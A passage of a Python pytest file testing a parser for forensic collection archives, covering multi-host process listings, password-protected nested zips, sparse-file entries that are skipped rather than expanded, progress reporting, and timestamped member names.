    with tarfile.open(source, "w:gz") as archive:
        for index in range(50):
            name = f"extracted/node-{index:03d}-20261102-1000/Process_and_Network/node-{index:03d}-20261102-1000-processes-ef.txt"
            add_tar(
                archive,
                name,
                f"UID PID PPID C STIME TTY TIME CMD\nroot {1000 + index} 1 0 10:00 ? 00:00 /tmp/test\n".encode(),
            )
    output = tmp_path / "out"
    output.mkdir()
    report = parse(source, output)
    with Path(report["outputs"][0]["csv"]).open(encoding="utf-8") as stream:
        result = list(csv.DictReader(stream))
    assert report["structured"] == 50 and report["raw"] == 0 and len(result) == 50
    assert len({row["Hôte"] for row in result}) == 50 and len({row["PID"] for row in result}) == 50
    assert not report["warnings"]


def test_nested_zip_signature_with_misleading_name_requests_password(tmp_path):
    pyzipper = pytest.importorskip("pyzipper")

    payload = io.BytesIO()
    with pyzipper.AESZipFile(payload, "w", encryption=pyzipper.WZ_AES) as archive:
        archive.setpassword(b"fixture-password")
        archive.writestr("nested/notes.txt", b"Count: 42\n")
    source = tmp_path / "catscale_sample.tar.gz"
    with tarfile.open(source, "w:gz") as archive:
        add_tar(archive, "catscale_out/System_Info/container.tar.gz", payload.getvalue())
    asked = []

    def ask(label, retry):
        asked.append((label, retry))
        return b"fixture-password"

    output = tmp_path / "out"
    output.mkdir()
    result = parse(source, output, request_password=ask)
    assert result["structured"] == 1
    assert len(asked) == 1 and asked[0][0].endswith("container.tar.gz")
    assert result["members"][-1]["path"].endswith("!/nested/notes.txt")


def test_cat_scale_directories_and_sparse_metadata_do_not_expand(tmp_path):
    source = tmp_path / "catscale_sample.tar"
    with tarfile.open(source, "w", format=tarfile.PAX_FORMAT) as archive:
        add_tar(archive, "catscale_out/Logs/empty", kind=tarfile.DIRTYPE)
        item = tarfile.TarInfo("catscale_out/Logs/sparse-log")
        item.size = 4
        item.pax_headers = {"GNU.sparse.map": "0,4", "GNU.sparse.size": str(400 * 1024**3)}
        archive.addfile(item, io.BytesIO(b"data"))
        add_tar(archive, "catscale_out/Logs/after.log", b"Nov  2 10:00:00 lab app[1]: fixture\n")
    output = tmp_path / "out"
    output.mkdir()
    report = parse(source, output)
    directory = next(m for m in report["members"] if m["path"].endswith("/empty"))
    assert directory["status"] == "directory"
    sparse = next(m for m in report["members"] if m["path"].endswith("/sparse-log"))
    assert sparse["status"] == "skipped" and sparse["kind"] == "sparse"
    assert sparse["size"] == 400 * 1024**3 and sparse["stored_size"] == 4
    assert report["structured"] == 1  # the next member must still be read
    assert report["inventoried"] == 1


def test_catscale_reports_nested_reading_and_compaction_progress(tmp_path):
    source = tmp_path / "catscale_sample.tar"
    with tarfile.open(source, "w") as archive:
        add_tar(archive, "catscale_out/Logs/notes.txt", b"Count: 42\n")
    output = tmp_path / "out"
    output.mkdir()
    updates = []
    parse(source, output, on_progress=lambda *args: updates.append(args))
    assert updates and updates[-1][0] == 1.0
    assert any("notes.txt" in member for _, _, member in updates)
    assert updates[-1][1] == 1


def test_timestamp_in_posix_archive_member_is_not_a_windows_drive(tmp_path):
    source = tmp_path / "catscale_sample.tar.gz"
    member = "catscale_out/Logs/report_2026-07-29T05:18:13Z.txt"
    with tarfile.open(source, "w:gz") as archive:
        add_tar(archive, member, b"Count: 42\n")
    output = tmp_path / "out"
    output.mkdir()
    report = parse(source, output)
    assert report["members"][-1]["status"] == "complete"
    assert report["members"][-1]["path"].endswith(member)
